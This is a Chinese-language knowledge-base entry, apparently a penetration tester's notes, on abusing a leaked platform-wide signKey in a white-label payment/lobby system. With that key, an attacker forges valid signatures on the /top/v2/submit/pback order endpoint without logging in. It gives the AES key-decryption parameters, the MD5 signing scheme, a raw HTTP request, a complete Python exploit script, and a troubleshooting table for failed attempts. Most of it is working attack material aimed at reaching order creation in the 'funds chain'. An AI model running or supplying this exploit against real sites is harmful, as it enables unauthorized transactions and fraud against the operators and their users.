# /top/v2/submit/pback：平台级 signKey 泄露 → 伪造合法签名进入建单逻辑

## 适用面

WG-lobby 系白标资金盘（`/hall/api/**` 网关 + `/top/v2/submit/*` 下单/预提交面，siteCode 白标，
前端 rolldown/Vite SPA）。同套系统通常只改 `siteCode` 与落地域名，接口形态一致。

本条是 KB 条目 `sitecode3316-hall-finance-paytypev4-signkey-unauth`（signKey 未授权泄露）
的**利用兑现步**：那一条证明了密钥泄露（且是平台级跨租户共享），本条证明该密钥**足以穿过
下单接口的验签**。

## 前置条件

1. 能访问目标 `/hall/api` 网关与 `/top/v2/submit/pback`（同一站点或同 IP 的落地域名）。
2. 已匿名读到平台级 `signKey`（32 位 hex）：
   `GET /hall/api/finance/payTypeV4?osType=4`，头 `siteCode: <租户号>` + `currency: <CNY|USDT>`，
   响应可能是 base64 密文，用 `k1=md5(token+md5hex(token))[2:18]`、IV `5421698523412578`、AES-128-CBC 解密。
3. **不需要任何账号/登录态**（token 用站点下发的匿名/游客 token 即可参与签名）。

## 签名算法

```
sign = md5( urlencode_sorted(业务参数) + "&key=" + signKey )
```

即除 `sign` 外参与签名的字段按**参数名字典序**拼 `k=v`、用 `&` 连接，末尾追加 `&key=<signKey>`，
取小写 32 位 hex。

本次实测报文参与签名的字段（缺一个就 316027）：

```
amount, nonceStr, siteCode, source, tid, time, token, type, userId, version
```

拼接结果形如：

```
amount=100&nonceStr=<随机串>&siteCode=3316&source=web&tid=150562&time=1794134511&token=<token>&type=3&userId=<uid>&version=1793935862000&key=<32位hex signKey>
```

> 注意 `version` 是前端 `Web-Version`（毫秒时间戳），不是版本号字符串。

## 复现步骤

### 1) 取服务端时间

```bash
curl -sk --noproxy '*' 'https://<host>/getServerTime?t=1'
# {"getServerTime":1794134422.068...}
# 取整数部分作为 time
```

### 2) 原始请求

```http
POST /top/v2/submit/pback HTTP/2
Host: <host>
Content-Type: application/json
x-data-mode: plain
siteCode: 3316
currency: USDT
token: <游客/成员 token>
Sign-key: c896
UserId: <userId>
Web-Version: 1793935862000
fingerprint: <任意指纹串>
device_id: <uuid>
cache: 0

{"formDataStr":"","cid":"150562","userId":"<userId>","amount":100,"currencyCode":"USDT",
 "siteCode":"3316","token":"<token>","tid":"150562","type":3,"time":1794134511,
 "source":"web","version":1793935862000,"language":"en","openWay":5,
 "payTypeId":"660187","xd":"1-1","mr":"","ld":"<uuid>","fp":"<指纹>","cut":"",
 "rn":"AbCd1234","payEntryId":"660187","nonceStr":"<随机串>","sKey":"c896",
 "channelType":"directPay",
 "sign":"<md5(见上)>"}
```

### 3) 判据：做正/负差分（关键）

只有同时拿到下面两个回显，才能证明「验签存在且已被穿过」：

| 变体 | 回显 | 含义 |
|---|---|---|
| 正确 sign | `{"code":1,"msg":"Data error, please contact technical customer service","data":{"code":"318005","success":false,"payAddress":"","orderNo":"","qrCode":"","verifyUrl":""}}` | **已过验签**，进入建单业务校验 |
| sign = `00000000000000000000000000000000` | `{"code":1,"msg":"Data verification error, please contact customer service","data":{"code":"316027","success":false}}` | 被验签层拒绝（阴性对照） |

看到 318005 就说明验签这一层已经不存在障碍；318005 的业务含义是
`formDataStr` / 渠道元数据不足，补齐后即可尝试真正建单。

### 4) 最小 python 片段

```python
import hashlib, time, json, uuid, urllib.request

HOST    = "https://<host>"
SIGNKEY = "<32位hex，来自 payTypeV4>"     # 平台级共享
SITE    = "3316"
TOKEN   = "<游客 token>"
UID     = "<userId>"

def sign(d: dict) -> str:
    items = sorted((k, v) for k, v in d.items() if k != "sign")
    s = "&".join(f"{k}={v}" for k, v in items) + "&key=" + SIGNKEY
    return hashlib.md5(s.encode()).hexdigest()

t = int(urllib.request.urlopen(
        f"{HOST}/getServerTime?t=1").read().decode()
        .split(":")[1].split(".")[0].strip('"}'))

body = {
    "formDataStr": "", "cid": "150562", "userId": UID, "amount": 100,
    "currencyCode": "USDT", "siteCode": SITE, "token": TOKEN, "tid": "150562",
    "type": 3, "time": t, "source": "web", "version": 1793935862000,
    "language": "en", "openWay": 5, "payTypeId": "660187", "xd": "1-1",
    "mr": "", "ld": str(uuid.uuid4()), "fp": "canaryfpid001", "cut": "",
    "rn": "AbCd1234", "payEntryId": "660187",
    "nonceStr": uuid.uuid4().hex[:16], "sKey": "c896", "channelType": "directPay",
}
body["sign"] = sign(body)

req = urllib.request.Request(
    f"{HOST}/top/v2/submit/pback",
    data=json.dumps(body).encode(),
    headers={"Content-Type": "application/json", "x-data-mode": "plain",
             "siteCode": SITE, "currency": "USDT", "token": TOKEN,
             "Sign-key": "c896", "UserId": UID,
             "Web-Version": "1793935862000",
             "fingerprint": "canaryfpid001",
             "device_id": body["ld"], "cache": "0"})
print(urllib.request.urlopen(req).read().decode())
```

## 为什么这条值得单独存

`signKey` 泄露条目（id=561）当时的边界是「写侧下单仍需成员态，41050 无权限」。
本条证明：**`/top/v2/submit/pback` 这条路不走成员态，只走签名**——
只要签名算对，服务端就把请求放进建单业务逻辑（318005 而非 316027/41050）。
这直接把「泄露密钥」升级为「可构造通过验签的下单请求」，是资金链路的关键一步。

## 失败排查

| 现象 | 原因 |
|---|---|
| `316027 Data verification error` | 签名算错：字段集与 body 不一致、字段顺序不是字典序、`version` 用了版本号字符串、signKey 取错（用了 `sKey` 短值） |
| `410099`/设备已登出 | `currency` 头缺失或不是该租户启用币种 |
| `41050 无权限` | 走的是成员态校验的别的接口（如 `pay/payListV5`），不是本条目标 |
| 318005 但补 formDataStr 后仍失败 | 渠道元数据（payTypeId/payEntryId/channelType）必须来自该租户真实通道清单（`payTypeV4` 的 `payKind.list[].payplatformid` 或 `pay/NOPayList`） |
| 404 / SPA 外壳 | 打到了 SPA 前端而非 API 网关，核对 Host/SNI 与 api_domain |